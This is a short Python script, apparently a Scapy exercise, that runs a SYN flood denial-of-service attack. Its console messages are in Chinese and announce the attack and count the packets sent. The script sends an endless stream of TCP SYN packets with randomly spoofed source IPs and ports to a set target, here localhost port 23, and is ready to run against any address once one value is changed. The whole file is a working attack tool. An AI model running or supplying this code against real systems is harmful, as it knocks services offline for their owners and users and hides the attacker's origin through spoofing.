from scapy.all import *
import random

target_ip = "127.0.0.1"
target_port = 23

count = 0
print("开始 SYN Flood 攻击...按 Ctrl+C 停止攻击")

try:
    while True:
        src_ip = f"{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}"
        src_port = random.randint(10000, 60000)
        ip = IP(src=src_ip, dst=target_ip)
        syn = TCP(sport=src_port, dport=target_port, flags="S")
        send(ip/syn, verbose=False)
        
        count += 1
        if count % 100 == 0:
            print(f"已发送 {count} 个 SYN 包")
            
except KeyboardInterrupt:
    print(f"\n攻击停止，共发送 {count} 个 SYN 包")